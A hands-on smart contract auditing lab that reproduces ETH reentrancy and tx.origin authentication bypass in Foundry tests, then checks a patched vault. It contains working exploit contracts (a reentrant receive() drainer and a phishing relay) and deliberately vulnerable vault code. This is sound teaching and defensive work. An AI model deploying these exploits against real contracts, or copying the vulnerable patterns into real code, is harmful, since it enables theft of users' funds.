---
title: "Lab W3-02: Auditing Reentrancy & Access Control in an ETH Vault"
linkTitle: "Lab W3-02: Reentrancy & RBAC"
weight: 90
description: "Hands-on smart contract auditing lab: identify and reproduce classic ETH reentrancy and tx.origin authentication bypass in Foundry, then verify CEI + ReentrancyGuard + msg.sender patches."
category: "Web3 Security"
tags:
  - "web3"
  - "lab"
  - "auditing"
  - "reentrancy"
  - "access-control"
  - "foundry"
---

## 1. Lab ID and Title

- **Lab ID:** `W3-02`
- **Title:** Auditing Reentrancy & Access Control in an ETH Vault
- **Study Area:** [02. Smart Contract Auditing](/web3/smart-contract-auditing/)

## 2. Difficulty

Intermediate

## 3. Estimated Duration

60 minutes

## 4. Learning Objectives

1. Identify **Checks-Effects-Interactions (CEI)** violations and `tx.origin` authorization flaws during manual Solidity review.
2. Write reproducible Foundry proof-of-concept tests demonstrating vault drainage via reentrant `receive()` callbacks and intermediate phishing contracts.
3. Implement and regression-test a hardened `SecureVault` using CEI, a reentrancy mutex, and strict `msg.sender` access control.

## 5. Prerequisites

- Read [02. Smart Contract Vulnerability Taxonomy](/web3/smart-contract-auditing/02-vulnerability-taxonomy/) and [03. Static Analysis Workflow](/web3/smart-contract-auditing/03-static-analysis-workflow/).
- Working Foundry (`forge`) installation.

## 6. Lab Environment

- **Toolchain:** Foundry (`forge` v1.10.1, Solc 0.8.x); optional Slither for static cross-check.
- **Network:** Isolated local EVM inside `forge test`.
- **Target Scope:** Educational `VulnerableVault` and `SecureVault` contracts.

## 7. Scenario

You are auditing an internal treasury vault (`VulnerableVault`) that holds pooled ETH deposits from multiple users and provides an `emergencySweep` function intended only for the contract owner. Your engagement requires confirming any Critical findings with executable Foundry PoCs and validating the patched implementation.

## 8. Technical Background

- **Classic Reentrancy:** Calling `msg.sender.call{value: bal}("")` transfers execution control to the recipient's `receive()` function before `balances[msg.sender] = 0` executes, enabling recursive withdrawals until the vault empties.
- **`tx.origin` Authorization Bypass:** Checking `require(tx.origin == owner)` inspects the transaction's originating EOA rather than the immediate caller (`msg.sender`). If `owner` invokes any untrusted third-party contract, that contract inherits `tx.origin == owner` and passes the check.

## 9. Step-by-Step Instructions

### Step 1: Initialize the Lab Workspace & Create `test/Lab02Audit.t.sol`

Create an isolated Foundry project (`forge init` automatically creates `src/`, `test/`, `lib/forge-std/`, and `foundry.toml`):

```bash
mkdir -p ~/web3-labs/lab-w3-02 && cd ~/web3-labs/lab-w3-02
forge init --no-git --force .
```

Now create `~/web3-labs/lab-w3-02/test/Lab02Audit.t.sol` inside the generated `test/` folder:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

contract VulnerableVault {
    address public owner;
    mapping(address => uint256) public balances;

    constructor() {
        owner = msg.sender;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "Zero balance");
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "ETH transfer failed");
        balances[msg.sender] = 0;
    }

    function emergencySweep(address payable to) external {
        require(tx.origin == owner, "Not owner");
        (bool ok, ) = to.call{value: address(this).balance}("");
        require(ok, "Sweep failed");
    }
}

contract SecureVault {
    address public owner;
    uint256 private locked = 1;
    mapping(address => uint256) public balances;

    modifier nonReentrant() {
        require(locked == 1, "ReentrancyGuard: reentrant call");
        locked = 2;
        _;
        locked = 1;
    }

    constructor() {
        owner = msg.sender;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "Zero balance");
        balances[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "ETH transfer failed");
    }

    function emergencySweep(address payable to) external nonReentrant {
        require(msg.sender == owner, "Not owner");
        (bool ok, ) = to.call{value: address(this).balance}("");
        require(ok, "Sweep failed");
    }
}

contract ReentrancyTester {
    VulnerableVault public immutable target;
    uint256 public stepCount;

    constructor(VulnerableVault _target) {
        target = _target;
    }

    function runAuditPoC() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    receive() external payable {
        if (address(target).balance >= 1 ether && stepCount < 5) {
            stepCount++;
            target.withdraw();
        }
    }
}

contract SecureReentrancyTester {
    SecureVault public immutable target;

    constructor(SecureVault _target) {
        target = _target;
    }

    function runAuditPoC() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    receive() external payable {
        if (address(target).balance >= 1 ether) {
            target.withdraw();
        }
    }
}

contract PhishingRelay {
    VulnerableVault public immutable target;
    address payable public immutable collector;

    constructor(VulnerableVault _target, address payable _collector) {
        target = _target;
        collector = _collector;
    }

    function claimBonus() external {
        target.emergencySweep(collector);
    }
}

contract Lab02AuditTest is Test {
    address owner = address(0xAAA1);
    address honestUser = address(0xBBB2);
    address collector = address(0xCCC3);

    function test_VulnerableReentrancyPoC() public {
        vm.prank(owner);
        VulnerableVault vault = new VulnerableVault();

        vm.deal(honestUser, 5 ether);
        vm.prank(honestUser);
        vault.deposit{value: 5 ether}();

        ReentrancyTester tester = new ReentrancyTester(vault);
        vm.deal(address(this), 1 ether);
        tester.runAuditPoC{value: 1 ether}();

        assertEq(address(vault).balance, 0);
        assertEq(address(tester).balance, 6 ether);
    }

    function test_VulnerableTxOriginBypass() public {
        vm.prank(owner);
        VulnerableVault vault = new VulnerableVault();
        vm.deal(honestUser, 3 ether);
        vm.prank(honestUser);
        vault.deposit{value: 3 ether}();

        PhishingRelay relay = new PhishingRelay(vault, payable(collector));
        vm.prank(owner, owner);
        relay.claimBonus();

        assertEq(address(vault).balance, 0);
        assertEq(collector.balance, 3 ether);
    }

    function test_SecureVaultBlocksReentrancyAndTxOrigin() public {
        vm.prank(owner);
        SecureVault vault = new SecureVault();

        vm.deal(honestUser, 5 ether);
        vm.prank(honestUser);
        vault.deposit{value: 5 ether}();

        SecureReentrancyTester tester = new SecureReentrancyTester(vault);
        vm.deal(address(this), 1 ether);
        vm.expectRevert("ETH transfer failed");
        tester.runAuditPoC{value: 1 ether}();

        vm.prank(collector, owner);
        vm.expectRevert("Not owner");
        vault.emergencySweep(payable(collector));

        assertEq(address(vault).balance, 5 ether);
    }
}
```

### Step 2: Execute & Inspect Call Trace

```bash
forge test --match-path test/Lab02Audit.t.sol -vvvv
```

## 10. Practical Tasks

1. Run with `-vvvv` and count how many nested `VulnerableVault::withdraw()` call frames execute before `balances[tester] = 0` finally commits.
2. Refactor `SecureVault` to add a `transferBalance(address to, uint256 amount)` function and verify that omitting `nonReentrant` on `transferBalance` creates a **cross-function reentrancy** path if CEI is violated.
3. Optional: Run `slither . --detect reentrancy-eth,tx-origin` against `VulnerableVault` vs. `SecureVault`.

## 11. Expected Output

Observed output from executing `Lab02Audit.t.sol` locally with Foundry v1.10.1:

```text
Ran 3 tests for test/Lab02Audit.t.sol:Lab02AuditTest
[PASS] test_SecureVaultBlocksReentrancyAndTxOrigin() (gas: 1059014)
[PASS] test_VulnerableReentrancyPoC() (gas: 1040388)
[PASS] test_VulnerableTxOriginBypass() (gas: 904595)
Suite result: ok. 3 passed; 0 failed; 0 skipped
```

## 12. Analysis Questions

1. Why did `test_SecureVaultBlocksReentrancyAndTxOrigin` revert with `"ETH transfer failed"` rather than `"ReentrancyGuard: reentrant call"`?
2. Why does Solidity 0.8+ NOT prevent classic reentrancy in `VulnerableVault.withdraw()` when `balances[msg.sender] = 0` (assignment) is used instead of `balances[msg.sender] -= bal`?
3. What would happen in `VulnerableVault` if `balances[msg.sender] -= bal` were used instead of `= 0`?

## 13. Remediation

- Enforce **Checks-Effects-Interactions (CEI)**: update `balances[msg.sender] = 0` before performing any external `.call`.
- Guard all state-changing external entrypoints with OpenZeppelin `ReentrancyGuard` (or `ReentrancyGuardTransient` on Cancun+).
- Authenticate callers strictly via `msg.sender` (OpenZeppelin `Ownable2Step` / `AccessControl`), never `tx.origin`.

## 14. References

- Solidity Security Considerations (Reentrancy & `tx.origin`) — [https://docs.soliditylang.org/en/latest/security-considerations.html](https://docs.soliditylang.org/en/latest/security-considerations.html)
- OpenZeppelin `ReentrancyGuard` & `Ownable2Step` — [https://docs.openzeppelin.com/contracts/5.x/api/access](https://docs.openzeppelin.com/contracts/5.x/api/access)
- SWC-107 (Reentrancy) & SWC-115 (`tx.origin`) — [https://swcregistry.io/](https://swcregistry.io/)
